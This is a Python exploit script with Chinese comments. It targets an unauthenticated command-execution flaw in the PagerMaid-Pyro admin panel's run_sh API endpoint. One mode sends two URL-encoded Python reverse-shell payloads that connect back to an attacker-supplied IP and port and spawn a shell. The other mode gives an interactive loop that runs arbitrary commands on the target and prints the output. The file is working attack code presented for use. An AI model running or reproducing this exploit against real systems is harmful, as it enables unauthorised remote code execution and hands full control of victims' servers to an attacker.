import argparse
import requests,warnings
import urllib3
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings()


def main():
    # 关闭警告
    urllib3.disable_warnings(InsecureRequestWarning)
    warnings.filterwarnings("ignore")
    banner = r"""
    __   .__             .__ 
        |__|  |__|    ______  |__|
        |  |  |  |   /  ___/  |  |
        |  |  |  |   \___ \   |  |
    /\__|  |  |__|  /____  >  |__|
    \______|             \/       

    """
    print(banner)
    parse = argparse.ArgumentParser(description="PagerMaid-Pyro后台管理系统 run_sh 存在未授权命令执行")
    parse.add_argument('-u', '--url', dest='url', type=str, help='请输入URL地址')
    args = parse.parse_args()
    if args.url:
        check(update(args.url))
    else:
        print('请输入参数')

# 调整url格式
def update(domain):
    if 'http' in domain:
        return domain
    else:
        return f'http://{domain}'

# 接收url，输入R反弹shell，输入I执行命令
def check(domain):
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:138.0) Gecko/20100101 Firefox/138.0',
    }
    seral = input('请选择利用方式：R(反弹shell)/I(执行命令):')
    if seral == 'R':
        ip = input('请输入IP:')
        port = input('请输入PORT:')
        url = f'{domain}/pagermaid/api/run_sh?cmd=export%20RHOST%3D%22{ip}%22%3Bexport%20RPORT%3D{port}%3Bpython%20-c%20%27import%20sys%2Csocket%2Cos%2Cpty%3Bs%3Dsocket.socket%28%29%3Bs.connect%28%28os.getenv%28%22RHOST%22%29%2Cint%28os.getenv%28%22RPORT%22%29%29%29%29%3B%5Bos.dup2%28s.fileno%28%29%2Cfd%29%20for%20fd%20in%20%280%2C1%2C2%29%5D%3Bpty.spawn%28%22sh%22%29%27'
        url2 = f'{domain}/pagermaid/api/run_sh?cmd=python3%20-c%20%27import%20socket%2Csubprocess%2Cos%3Bs%3Dsocket.socket%28socket.AF_INET%2Csocket.SOCK_STREAM%29%3Bs.connect%28%28%22{ip}%22%2C{port}%29%29%3Bos.dup2%28s.fileno%28%29%2C0%29%3B%20os.dup2%28s.fileno%28%29%2C1%29%3Bos.dup2%28s.fileno%28%29%2C2%29%3Bimport%20pty%3B%20pty.spawn%28%22sh%22%29%27'

        response = requests.get(url,headers=headers,verify=False)
        response2 = requests.get(url2,headers=headers,verify=False)

    elif seral == 'I':
        while 1:
            command = input('shell#')
            url = f'{domain}/pagermaid/api/run_sh?cmd={command}'
            response = requests.get(url,headers=headers,verify=False,timeout=3)
            print(response.text)

if __name__ == '__main__':
    main()